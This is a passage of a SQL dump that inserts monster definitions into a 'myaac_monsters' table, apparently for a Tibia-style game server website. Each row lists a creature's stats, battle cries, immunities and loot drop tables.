(12906, 0, 'Toxic Coil', 0, 110000, 200000, 190, 1, '[\"Sssssouls for the one\",\"Tsssse one will risssse again\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2152\",\"count\":\"90\",\"chance\":\"40500\"},{\"id\":\"2470;2195;2492;3968;2516\",\"count\":\"1\",\"chance\":\"100000\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"25000\"},{\"id\":\"43549\",\"count\":\"1\",\"chance\":\"5000\"},{\"id\":\"9932;7730;2503;13756;5892;11144;11241;22726;25380;41048;22397;22396;28999\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(12907, 0, 'Warlock', 0, 37375, 35500, 65, 0, '[\"Learn the secret of our magic! YOUR death!\",\"Even a rat is a better mage than you.\",\"We don\'t like intruders!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"36500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"3t6500\"},{\"id\":\"2679\",\"count\":\"5\",\"chance\":\"55000\"},{\"id\":\"2689\",\"count\":\"1\",\"chance\":\"22500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"5912;5909\",\"count\":\"1\",\"chance\":\"5000\"}]', NULL),
(12908, 0, 'Banshee', 0, 39375, 37000, 85, 0, '[\"Dance for me your dance of death!\",\"Let the music play!\",\"I will mourn your death!\",\"Are you ready to rock?\",\"Feel my gentle kiss of death.\",\"That\'s what I call easy listening!\",\"IIIIEEEeeeeeehhhHHHH!\"]', '[\"drown\",\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"36500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"36500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12909, 0, 'Ward Barbarian', 0, 110000, 200000, 115, 0, '[\"Learn the secret of our magic! YOUR death!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12910, 0, 'Young Sea Serpent', 390, 11750, 12000, 65, 0, '[\"CHHHRRRR\",\"HISSSS\"]', '[\"ice\",\"paralyze\",\"invisible\",\"drown\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"31000\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"31000\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"31000\"},{\"id\":\"2672\",\"count\":\"3\",\"chance\":\"35000\"},{\"id\":\"2195\",\"count\":1,\"chance\":\"800\"},{\"id\":\"7903\",\"count\":1,\"chance\":\"400\"},{\"id\":\"7886\",\"count\":1,\"chance\":\"200\"},{\"id\":\"2536\",\"count\":1,\"chance\":\"200\"},{\"id\":\"7885\",\"count\":1,\"chance\":\"100\"},{\"id\":\"7884\",\"count\":1,\"chance\":\"20\"}]', NULL),
(12911, 0, 'Golden Servant', 0, 39500, 37500, 85, 0, '[\"Error. LOAD \'PROGRAM\",\"8,1\",\"Remain. Obedient.\"]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'energy', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"36500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"36500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"13758\",\"count\":\"1\",\"chance\":\"1500\"}]', NULL),
(12912, 0, 'Iron Servant', 0, 39500, 37500, 85, 0, '[\"Error. LOAD \'PROGRAM\",\"8,1\",\"Remain. Obedient.\"]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'energy', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"36500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"36500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"13758\",\"count\":\"1\",\"chance\":\"1500\"}]', NULL),
(12913, 0, 'Diamond Servant', 0, 39500, 37500, 85, 0, '[\"Error. LOAD \'PROGRAM\',8,1\",\"Remain. Obedient.\"]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'energy', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"36500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"36500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"13758\",\"count\":\"1\",\"chance\":\"1500\"}]', NULL),
(12914, 0, 'Hellspawn', 0, 40500, 38500, 85, 1, '[\"Your fragile bones are like toothpicks to me.\",\"You little weasel will not live to see another day.\",\"I\'m just a messenger of what\'s yet to come.\",\"HRAAAAAAAAAAAAAAAARRRR\",\"I\'m taking you down with me!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"36500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"36500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"11221\",\"count\":\"1\",\"chance\":\"3000\"}]', NULL),
(12915, 0, 'Hellfire Warden', 0, 180000, 450000, 115, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"40500\"},{\"id\":\"18449\",\"count\":\"1\",\"chance\":\"10000\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"13756;11144;15434;22726;25380;41048;41197;2646;37463;15490;5892;2131;6391;11241;22397;22396;28999\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(12916, 0, 'Dark Apprentice', 0, 24750, 22000, 160, 0, '[\"Outch!\",\"Oops, I did it again.\",\"From the spirits that I called Sir, deliver me!\",\"I must dispose of my masters enemies!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"69\",\"chance\":\"40500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"2193\",\"count\":\"1\",\"chance\":\"1000\"}]', NULL),
(12917, 0, 'Dark Magician', 0, 24750, 22000, 160, 0, '[\"Feel the power of my runes!\",\"Killing you is getting expensive!\",\"My secrets are mine alone!\",\"Stand Still!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"69\",\"chance\":\"40500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"2193\",\"count\":\"1\",\"chance\":\"1500\"}]', NULL);
INSERT INTO `myaac_monsters` (`id`, `hidden`, `name`, `mana`, `exp`, `health`, `speed_lvl`, `use_haste`, `voices`, `immunities`, `elements`, `summonable`, `convinceable`, `pushable`, `canpushitems`, `canwalkonenergy`, `canwalkonpoison`, `canwalkonfire`, `runonhealth`, `hostile`, `attackable`, `rewardboss`, `defense`, `armor`, `canpushcreatures`, `race`, `loot`, `summons`) VALUES
(12918, 0, 'Dark Monk', 0, 24750, 24000, 160, 1, '[\"You are no match to us!\",\"This is where your path will end!\",\"Your end has come!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"69\",\"chance\":\"40500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"2193\",\"count\":\"1\",\"chance\":\"1000\"}]', NULL),
(12919, 0, 'Plagueroot', 0, 33000, 27000, 110, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"46000\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"46000\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"11231\",\"count\":\"1\",\"chance\":\"200\"}]', NULL),
(12920, 0, 'Black Knight', 0, 32000, 29000, 115, 0, '[\"MINE!\",\"No prisoners!\",\"NO MERCY!\",\"By Bolg\'s Blood!\",\"You\'re no match for me!\"]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"60\",\"chance\":\"8250\"},{\"id\":\"2148\",\"count\":\"30\",\"chance\":\"8250\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"27633\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12921, 0, 'Infernalist', 0, 37625, 33500, 140, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43000\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43000\"},{\"id\":\"9693\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12922, 0, 'Elf Arcanist', 0, 37375, 35500, 165, 0, '[\"Feel my wrath!\",\"For the Daughter of the Stars!\",\"I\'ll bring balance upon you!\",\"Tha\'shi Cenath!\",\"Vihil Ealuel!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"46000\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"46000\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12923, 0, 'Elf Scout', 0, 37375, 35500, 165, 0, '[\"Tha\'shi Ab\'Dendriel!\",\"Feel the sting of my arrows!\",\"Thy blood will quench the soil\'s thirst!\",\"Evicor guide my arrow.\",\"Your existence will end here!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"36500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"36500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12924, 0, 'Elf Royal', 0, 110000, 190000, 165, 0, '[\"Feel my wrath!\",\"For the Daughter of the Stars!\",\"I\'ll bring balance upon you!\",\"Tha\'shi Cenath!\",\"Vihil Ealuel!\"]', '[\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"100\",\"chance\":\"75000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"3000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"41241\",\"count\":\"1\",\"chance\":\"200\"},{\"id\":\"11241\",\"count\":\"1\",\"chance\":\"8000\"},{\"id\":\"5922\",\"count\":\"1\",\"chance\":\"15000\"},{\"id\":\"26401\",\"count\":\"1\",\"chance\":\"1500\"}]', NULL),
(12925, 0, 'Elf', 0, 1000, 35500, 165, 0, '[\"Ulathil beia Thratha!\",\"Bahaha aka!\",\"You are not welcome here.\",\"Flee as long as you can.\",\"Death to the defilers!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"36500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"36500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12926, 0, 'Death Mage', 0, 180000, 250000, 115, 0, '[\"Learn the secret of our magic! YOUR death!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12927, 0, 'Walker', 0, 85000, 150000, 215, 0, '[]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43000\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43000\"},{\"id\":\"2148\",\"count\":\"65\",\"chance\":\"43000\"},{\"id\":\"2498;2516;2466;2470\",\"count\":1,\"chance\":\"8000\"},{\"id\":\"7884;2536;2195;2487\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"2519;2491;2488;2492\",\"count\":1,\"chance\":\"5000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"100\"}]', NULL),
(12928, 0, 'Orclops Ravager', 0, 45000, 45000, 150, 0, '[\"Crushing! Smashing! Ripping! Yeah!!\",\"It\'s clobberin time!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"4500\"},{\"id\":\"27049\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12929, 0, 'Swamp Snapper', 0, 52000, 80000, 140, 0, '[\"You will ssuch a fine ssstatue!\",\"There isss no chhhanccce of esscape\",\"Are you tired or why are you moving thhat sslow\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"4500\"},{\"id\":\"10603\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"20102\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12930, 0, 'Shaper Matriarch', 0, 42000, 38000, 100, 0, '[\"Tar Marra Zik Tazz!\",\"Kur Tar Razka!\"]', '[\"paralyze\",\"invisible\"]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"4500\"},{\"id\":\"5913\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12931, 0, 'Elder Wyrm', 0, 42000, 38000, 100, 0, '[\"Shriiiek\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"4500\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12932, 0, 'Plagirath', 0, 160000, 320000, 115, 0, '[\"BOOOOOOOMMM!!!!!\",\"WITHER AND DIE\",\"DEATH AND DECAY\",\"I CAN SENSE YOUR BODIES ROOTING!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"2160\",\"count\":\"30\",\"chance\":\"100000\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"10000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2300\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"11241\",\"count\":\"1\",\"chance\":\"8000\"}]', NULL),
(12933, 0, 'Nightmare', 0, 52000, 80000, 140, 0, '[\"Close your eyes... I want to show you something.\",\"I will haunt you forever!\",\"Pffffrrrrrrrrrrrr.\",\"I will make you scream.\",\"Take a ride with me.\",\"Weeeheeheeeheee!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"4500\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12934, 0, 'Cerberus', 0, 500000, 2500000, 215, 0, '[\"Doomed be the living!\",\"Death awaits all!\",\"Thy living flesh offends me!\",\"Death and Decay!\",\"You will endure agony beyond thy death!\",\"Pain sweet pain!\",\"Come to me my children!\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[]', NULL),
(12935, 0, 'Nightmare Scion', 0, 48000, 51000, 90, 0, '[\"Weeeheeheee!\",\"Pffffrrrrrrrrrrrr.\",\"Peak a boo, I killed you!\"]', '[\"earth\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"15\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"4500\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12936, 0, 'Royal Man', 0, 80000, 105000, 105, 0, '[\"I will silence you forever!\",\"You saw something you shouldn\'t!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"5741;2645\",\"count\":\"1\",\"chance\":\"12000\"},{\"id\":\"11302;11301;11304;11303\",\"count\":\"1\",\"chance\":\"6000\"},{\"id\":\"8891;9931;11356\",\"count\":\"1\",\"chance\":\"12000\"},{\"id\":\"2522;2520;11117\",\"count\":\"1\",\"chance\":\"5000\"},{\"id\":\"8889;8887;12607\",\"count\":\"1\",\"chance\":\"7100\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12937, 0, 'Jungle Beasts', 0, 80000, 95000, 105, 0, '[\"Doomed be the living!\",\"Death awaits all!\",\"Thy living flesh offends me!\",\"Death and Decay!\",\"You will endure agony beyond thy death!\",\"Pain sweet pain!\",\"Come to me my children!\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"25\",\"chance\":\"65000\"},{\"id\":\"11302;11301;11304;11303;8891;9931;11356;2645\",\"count\":1,\"chance\":\"3000\"},{\"id\":\"8889;8887;12607;8880;2522;2520;11117;5741\",\"count\":1,\"chance\":\"4500\"},{\"id\":\"30843\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12938, 0, 'Steelbeak', 0, 39500, 40000, 85, 0, '[]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"36500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"36500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"8309\",\"count\":\"1\",\"chance\":\"2000\"}]', NULL),
(12939, 0, 'Titanica', 390, 14250, 12000, 219, 0, '[\"CHHHRRRR\",\"HISSSS\"]', '[\"paralyze\",\"invisible\",\"drown\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"31000\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"31000\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"31000\"},{\"id\":\"2195;7903;7886\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"2536;7885;7884\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"13305\",\"count\":\"1\",\"chance\":\"10\"}]', NULL),
(12940, 0, 'Blazebringer', 0, 37375, 45500, 165, 0, '[\"Feel my wrath!\",\"For the Daughter of the Stars!\",\"I\'ll bring balance upon you!\",\"Tha\'shi Cenath!\",\"Vihil Ealuel!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"46000\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"46000\"},{\"id\":\"18425\",\"count\":\"1\",\"chance\":\"400\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12941, 0, 'Donkey', 0, 110000, 280000, 115, 0, '[\"Learn the secret of our magic! YOUR death!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"13537\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
